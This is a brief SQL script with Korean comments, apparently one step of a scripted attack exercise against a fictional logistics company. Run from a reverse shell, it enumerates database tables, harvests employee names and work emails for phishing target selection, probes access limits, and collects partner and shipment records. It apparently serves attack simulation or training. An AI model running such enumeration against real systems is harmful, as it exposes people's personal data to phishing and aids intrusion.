-- ============================================================
-- 1단계 — webapp_user 로 DB 열거 (A1-06 ~ A1-09)
-- ============================================================
-- 사용법 (웹 EC2 리버스셸에서):
--   mysql -h 10.20.30.20 -u webapp_user -p skylogis_db < 03-db-enum-webapp-user.sql
--   비밀번호: <accounts-registry.md §3: webapp_user>
-- ============================================================

-- A1-06: 테이블 목록
SHOW TABLES;

-- A1-07: 직원 정보 수집 (피싱 대상 선정)
SELECT employee_no, employee_name, department, work_email
  FROM employees
 ORDER BY department, employee_no;

-- A1-08: 접근 한계 확인 — ERROR 1142 기대
SELECT * FROM shipment_recipients LIMIT 1;
SELECT * FROM partner_accounts LIMIT 1;

-- A1-09: 추가 정보 수집
SELECT partner_id, company_name, business_no FROM partners LIMIT 10;
SELECT shipment_id, tracking_no, status FROM shipments LIMIT 10;
